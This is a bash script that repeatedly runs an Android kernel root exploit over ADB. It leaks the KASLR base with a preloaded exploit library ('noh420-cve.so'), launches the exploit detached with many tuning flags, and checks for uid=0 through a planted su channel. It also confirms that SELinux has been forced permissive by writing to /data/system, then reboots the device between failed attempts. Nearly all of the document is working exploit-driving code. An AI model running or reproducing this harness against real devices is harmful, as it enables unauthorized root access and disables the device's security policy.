#!/bin/bash
# Auto-retry exploit with a REBOOT after each attempt (exploit refuses same-boot rerun).
# Each boot: re-leak KASLR base (changes on reboot), launch the exploit DETACHED via
# setsid so the persistent root_cmd runner survives ADB disconnect, poll su channel,
# then reboot for the next attempt. Stops on confirmed root or after MAX attempts.
export MSYS_NO_PATHCONV=1
# Device serial: set NOH_DEVICE=<serial> to pin a specific device, otherwise
# auto-detect the first connected non-emulator device.
DEV="${NOH_DEVICE:-$(adb devices 2>/dev/null | awk '$2=="device" && $1 !~ /^emulator-/ {print $1; exit}')}"
if [ -z "$DEV" ]; then echo "no device found: connect via USB or set NOH_DEVICE=<serial>"; exit 1; fi
LOG="$(dirname "$0")/retry_root.log"
MAX="${1:-6}"

wait_online() {
  for j in $(seq 1 120); do
    if adb devices 2>/dev/null | grep -q "^${DEV}[[:space:]].*device$"; then
      bc=$(adb -s "$DEV" shell "getprop sys.boot_completed" 2>/dev/null | tr -d '\r')
      [ "$bc" = "1" ] && return 0
    fi
    sleep 3
  done
  return 1
}

get_bootid() { adb -s "$DEV" shell "cat /proc/sys/kernel/random/boot_id" 2>/dev/null | tr -d '\r'; }

# clean stale root channel state from any previous boot
clean_channel() {
  adb -s "$DEV" shell "rm -rf /data/local/tmp/root_owner; rm -f /data/local/tmp/root_cmd /data/local/tmp/root_done /data/local/tmp/root_out /data/local/tmp/.cve_miscfops_poison" >/dev/null 2>&1
}

: > "$LOG"
for i in $(seq 1 "$MAX"); do
  echo "===== ATTEMPT $i $(date +%H:%M:%S) =====" | tee -a "$LOG"
  wait_online || { echo "device offline, abort" | tee -a "$LOG"; break; }
  clean_channel
  OLD_BID=$(get_bootid)
  UPT=$(adb -s "$DEV" shell "cat /proc/uptime" 2>/dev/null | cut -d' ' -f1)
  echo "uptime=$UPT bootid=$OLD_BID" | tee -a "$LOG"
  BASE=$(adb -s "$DEV" shell "LD_PRELOAD=/data/local/tmp/noh420-cve.so SLIDE_ONLY=1 /system/bin/true 2>&1" 2>/dev/null | grep -oE 'base=[0-9a-f]{16}' | tail -1 | cut -d= -f2)
  echo "base=$BASE" | tee -a "$LOG"
  [ -z "$BASE" ] && { echo "leak failed, will reboot" | tee -a "$LOG"; adb -s "$DEV" reboot >/dev/null 2>&1; continue; }

  # Launch DETACHED inside the device: setsid + nohup + full redirection means the
  # root_cmd runner (child of the uid-0 worker) is NOT killed when ADB drops the
  # shell session. PTY_RELAY intentionally omitted: its worker loop is not needed
  # for the file-channel su and it previously wedged hu deployment.
  adb -s "$DEV" shell "setsid nohup env LD_PRELOAD=/data/local/tmp/noh420-cve.so EXP_LOG=1 EXP_SYNC_LOG=1 SLIDE_BASE=0x${BASE} HOG_MB=384 TWO_REQUEUE=1 EXP_NO_SYSCALL_CHECK=1 KERNEL_PAGE_TRIES=8 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 ROOT_SHELL_ONLY=1 KEEP_PERM=1 EXPLOIT_ATTEMPTS=8 /system/bin/true </dev/null >/data/local/tmp/exp_detached.log 2>&1 & echo LAUNCHED" >> "$LOG" 2>&1

  # Poll root readiness for this boot. Use a FAST probe: trigger su in the
  # background and read root_out directly with a short wait, instead of the
  # su wrapper's 30s blocking loop (90 x 30s = 48min when the runner is dead).
  ROOTED=0
  for p in $(seq 1 90); do
    sleep 2
    # fire su once (non-blocking on device), then poll root_out for <=4s
    adb -s "$DEV" shell "nohup /data/local/tmp/su -c id >/dev/null 2>&1 &" >/dev/null 2>&1
    R=""
    for q in $(seq 1 8); do
      sleep 0.5
      R=$(adb -s "$DEV" shell "cat /data/local/tmp/root_out 2>/dev/null" 2>/dev/null)
      echo "$R" | grep -q "uid=0" && break
    done
    # root_owner/info with "uid=0" is an independent success marker.
    OWNER=$(adb -s "$DEV" shell "grep -ao 'uid=0' /data/local/tmp/root_owner/info 2>/dev/null | head -1" 2>/dev/null | tr -d '\r')
    if echo "$R" | grep -q "uid=0" || [ "$OWNER" = "uid=0" ]; then
      # uid=0 alone is NOT enough: the hvc3 fake-policydb redirect (permissive)
      # is installed asynchronously after root. Mounting /debug_ramdisk before
      # permissive is live fails "Permission denied" -- the source of the
      # "probabilistic mount failure". Verify permissive via a /data/system
      # write; wait up to ~60s for the policy redirect to land.
      PERM_OK=0
      for w in $(seq 1 12); do
        adb -s "$DEV" shell "/data/local/tmp/su -c 'touch /data/system/.rootperm 2>/dev/null && rm -f /data/system/.rootperm && echo PERM_OK' 2>/dev/null" 2>/dev/null | grep -q PERM_OK && { PERM_OK=1; break; }
        sleep 5
      done
      if [ "$PERM_OK" = "1" ]; then
        ROOTED=1
        [ -z "$R" ] && R="root_owner: $OWNER (file-root runner up)"
        echo "su_check: $R" | tee -a "$LOG"
        echo "permissive: /data/system writable" | tee -a "$LOG"
        echo "*** ROOT CONFIRMED at attempt $i ***" | tee -a "$LOG"
        break
      else
        echo "uid=0 but permissive not live after 60s -- this boot's CFI stage lost, reboot" | tee -a "$LOG"
        break
      fi
    fi
    # early-exit if the exploit already gave up on this boot
    if adb -s "$DEV" shell "grep -aq 'exploit failed after' /data/local/tmp/exp_detached.log 2>/dev/null && echo FAIL" 2>/dev/null | grep -q FAIL; then
      echo "exploit failed on this boot, rebooting early (poll=$p)" | tee -a "$LOG"
      break
    fi
  done
  [ "$ROOTED" = "1" ] && break

  echo "su_check (last): $R" | tee -a "$LOG"
  echo "rebooting for next attempt..." | tee -a "$LOG"
  adb -s "$DEV" reboot >/dev/null 2>&1
  for j in $(seq 1 120); do
    if adb devices 2>/dev/null | grep -q "^${DEV}[[:space:]].*device$"; then
      bc=$(adb -s "$DEV" shell "getprop sys.boot_completed" 2>/dev/null | tr -d '\r')
      nb=$(get_bootid)
      [ "$bc" = "1" ] && [ -n "$nb" ] && [ "$nb" != "$OLD_BID" ] && break
    fi
    sleep 3
  done
done
echo "DONE $(date +%H:%M:%S)" | tee -a "$LOG"
